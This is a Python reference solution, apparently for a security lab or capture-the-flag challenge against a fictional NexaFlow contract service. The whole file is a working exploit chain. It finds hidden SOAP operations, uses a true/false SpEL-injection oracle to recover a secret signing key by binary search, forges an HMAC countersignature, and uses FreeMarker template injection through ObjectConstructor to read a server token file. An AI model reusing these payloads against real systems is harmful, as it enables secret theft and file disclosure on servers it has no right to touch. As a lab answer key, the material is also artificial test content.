#!/usr/bin/env python3
"""SOAP-INS-01 Countersigned contracts: a yes/no condition to a trusted layout. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. SOAP   ContractService's WSDL lists two operations the Developers page leaves out: CheckApprovalCondition and
          RenderCountersigned. GetContractsOffice shows the office's countersignKey, masked.
2. SOAP   CheckApprovalCondition evaluates a SpEL condition (read-only data binding) against an approval
          request whose office carries the countersign key, and answers only true or false: a binary search
          with >= reads the key, four checks a hex character.
3. page   Administration -> Contract layouts: a layout uploaded with HMAC-SHA256(key, body) is countersigned.
4. SOAP   RenderCountersigned prints countersigned layouts with FreeMarker's default class resolver:
          ObjectConstructor builds a java.util.Scanner over the node token file.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/ContractService"
NS = "urn:nexaflow:contracts"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
ACCOUNT = "KRD-10053"
HEX = "0123456789abcdef"
KEY_LENGTH = 24
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
# A layout that builds java.util.Scanner(java.io.File(node token)) with FreeMarker's ObjectConstructor.
LAYOUT = ('<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>'
          '<p>Agreement ${contract.number}: '
          '${oc("java.util.Scanner", oc("java.io.File", "' + TOKEN_FILE + '")).next()}</p>')


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.user = user
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        """A ContractService call with the WS-Security UsernameToken it requires (PasswordText = API key)."""
        header = (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>Tom Becker</wsse:Username>'
                  f'<wsse:Password Type="{PASSWORD_TEXT}">{self.key}</wsse:Password></wsse:UsernameToken>'
                  "</wsse:Security>")
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Header>{header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def check(nf: NexaFlow, condition: str) -> SoapAnswer:
    return nf.soap("CheckApprovalCondition", f'<c:CheckApprovalCondition xmlns:c="{NS}"><customerAccount>{ACCOUNT}'
                                             f"</customerAccount><condition>{html.escape(condition, quote=False)}"
                                             "</condition></c:CheckApprovalCondition>")


def approved(nf: NexaFlow, condition: str) -> bool:
    r = check(nf, condition)
    if r.fault is not None:
        raise Blocked(f"step 2: the condition {condition!r} could not be checked ({r.fault})")
    return r.value("approved") == "true"


def render(nf: NexaFlow, layout_id: str) -> SoapAnswer:
    return nf.soap("RenderCountersigned", f'<c:RenderCountersigned xmlns:c="{NS}"><layoutId>{layout_id}</layoutId>'
                                          f"<customerAccount>{ACCOUNT}</customerAccount></c:RenderCountersigned>")


def upload(nf: NexaFlow, name: str, body: str, countersignature: str) -> tuple[int, str]:
    return nf.post_form("/contracts/layouts", {"name": name, "body": body, "countersignature": countersignature})


def step1_operations(nf: NexaFlow) -> list[str]:
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    office = nf.soap("GetContractsOffice", f'<c:GetContractsOffice xmlns:c="{NS}"/>')
    shown = office.element.find("office") if office.fault is None else None
    print(f"[1] WSDL operations {operations}; not on the Developers page: {hidden}")
    if shown is not None:
        print(f"    GetContractsOffice: {shown.findtext('name')}, approval limit {shown.findtext('approvalLimit')}, "
              f"countersignKey {shown.findtext('countersignKey')}")
    if "CheckApprovalCondition" not in hidden or "RenderCountersigned" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    return hidden


def step2_countersign_key(nf: NexaFlow) -> str:
    if not (approved(nf, "contract.value > 0") and not approved(nf, "contract.value < 0")):
        raise Blocked("step 2: conditions do not change the answer")
    if not approved(nf, "office.countersignKey >= ''"):
        raise Blocked("step 2: the office holds no countersign key")
    key, checks = "", 2
    for _ in range(KEY_LENGTH):                     # key >= prefix + c holds when the next character is c or later
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if approved(nf, f"office.countersignKey >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not approved(nf, f"office.countersignKey == '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"[2] CheckApprovalCondition office.countersignKey >= '…': key {key} "
          f"({checks + 1} checks, confirmed with ==)")
    return key


def step3_countersigned_layout(nf: NexaFlow, key: str) -> str:
    countersignature = hmac.new(key.encode(), LAYOUT.encode(), hashlib.sha256).hexdigest()
    status, page = upload(nf, "Approved MSA layout", LAYOUT, countersignature)
    match = re.search(r"uploaded as (cl_[0-9a-f]{8}) \((countersigned|draft)\)", page)
    if not match or match.group(2) != "countersigned":
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 3: the layout was not countersigned ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[3] Administration → Contract layouts: {match.group(1)} uploaded, countersigned "
          f"(HMAC-SHA256 {countersignature[:16]}…)")
    return match.group(1)


def step4_node_token(nf: NexaFlow, layout_id: str) -> str:
    r = render(nf, layout_id)
    printed = r.value("html") or ""
    token = TOKEN_RE.search(printed)
    if r.fault is not None or not token:
        raise Blocked(f"step 4: the countersigned layout did not print the node token ({r.status}: {r.fault})")
    print(f"[4] RenderCountersigned {layout_id}: {re.sub('<[^>]+>', '', printed)}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_operations(nf)
    key = step2_countersign_key(nf)
    layout_id = step3_countersigned_layout(nf, key)
    return step4_node_token(nf, layout_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="tom.becker")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the contract service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
